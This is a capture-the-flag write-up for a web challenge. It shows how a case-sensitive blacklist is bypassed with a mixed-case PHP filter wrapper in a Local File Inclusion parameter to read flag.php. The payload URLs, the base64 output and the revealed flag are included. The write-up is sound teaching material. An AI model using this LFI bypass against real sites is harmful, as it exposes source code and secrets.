# Challenge Name  
**Source Inspector**

---

## Approach  

A web exploitation challenge featuring a Local File Inclusion (LFI) vulnerability with a keyword blacklist filter. The filter checks for lowercase PHP wrapper keywords, which can be bypassed using mixed case to read the source code of `flag.php`.

### Step 1: Initial Analysis  
- Challenge URL: `https://daemon.lovestoblog.com`
- Site had JavaScript anti-bot challenge using AES encryption (solved via cookies)
- Main application uses a `page` parameter for file inclusion: `?page=hello.txt`
- `flag.php` exists but displays blank (PHP code executes instead of displaying)
- Need to use PHP filters to read source code

### Step 2: Core Technique  
- **PHP Filter Wrapper with Case Bypass**
- Standard filter attempts were blocked:
  ```
  php://filter/convert.base64-encode/resource=flag.php (blocked)
  php://filter/read=convert.base64-encode/resource=flag.php (blocked)
  php://filter/string.rot13/resource=flag.php (blocked)
  ```
- Key observation: Filter checked for **lowercase** keywords only
- **PHP stream wrappers are CASE-INSENSITIVE** but the blacklist was not

### Step 3: Implementation  
**Successful payload using mixed case:**
```
?page=Php://Filter/convert.Base64-Encode/resource=flag.php
```

Full URL:
```
https://daemon.lovestoblog.com/?page=Php://Filter/convert.Base64-Encode/resource=flag.php
```

### Step 4: Extraction  
Response contained Base64 encoded data:
```
PD9waHAKJGZsYWcgPSAicm9vdHtwaHBfd3JhcHBlcnNfcjN2M2FsX3MzY3IzdHN9IjsKPz4K
```

Decoded:
```php
<?php
$flag = "root{php_wrappers_r3v3al_s3cr3ts}";
?>
```

---

## Flag  

```
root{php_wrappers_r3v3al_s3cr3ts}
```

---

## Tools Used  

- curl – HTTP requests with proper User-Agent and cookies
- Base64 Decoder – Decoding filter output
- Browser DevTools – Analyzing anti-bot JavaScript challenge
- PHP Knowledge – Understanding stream wrapper behavior
